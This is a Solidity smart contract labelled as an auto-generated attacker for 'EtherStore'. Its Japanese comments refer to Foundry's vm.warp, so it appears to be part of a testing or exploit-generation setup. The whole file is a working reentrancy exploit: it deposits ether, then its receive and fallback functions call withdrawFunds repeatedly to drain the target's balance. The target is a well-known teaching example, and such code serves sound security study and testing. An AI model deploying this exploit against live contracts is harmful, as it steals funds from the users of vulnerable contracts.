// SPDX-License-Identifier: MIT
// Auto-generated Attacker for EtherStore
// Pattern: standard
pragma solidity ^0.8.20;

interface IEtherStore {
    function depositFunds() external payable;
    function withdrawFunds(uint256 amount) external;
    function balances(address) external view returns (uint256);
}

contract EtherStore_Attacker {
    IEtherStore public target;
    uint256 public attackAmount;
    uint256 public attackCount;
    uint256 public maxAttacks;

    constructor(address _target, uint256 _maxAttacks) {
        target = IEtherStore(_target);
        maxAttacks = _maxAttacks;
    }

    /// @notice Step 1: 入金のみ（unlockTime = now が設定される）
    function deposit() external {
        uint256 amount = address(this).balance;
        require(amount > 0, "no ether to deposit");
        attackAmount = amount;
        attackCount = 0;
        target.depositFunds{value: amount}();
    }

    /// @notice Step 2: vm.warp 後に呼び出し — withdraw + リエントランシー
    function triggerAttack() external {
        target.withdrawFunds(attackAmount);
    }

    /// @notice 後方互換: deposit + withdraw を一括実行（タイムロックなしの場合用）
    function attack() external payable {
        attackAmount = msg.value;
        attackCount = 0;
        target.depositFunds{value: msg.value}();
        target.withdrawFunds(attackAmount);
    }

    receive() external payable {
        attackCount++;
        if (address(target).balance >= attackAmount && attackCount < maxAttacks) {
            target.withdrawFunds(attackAmount);
        }
    }

    fallback() external payable {
        attackCount++;
        if (address(target).balance >= attackAmount && attackCount < maxAttacks) {
            target.withdrawFunds(attackAmount);
        }
    }
}
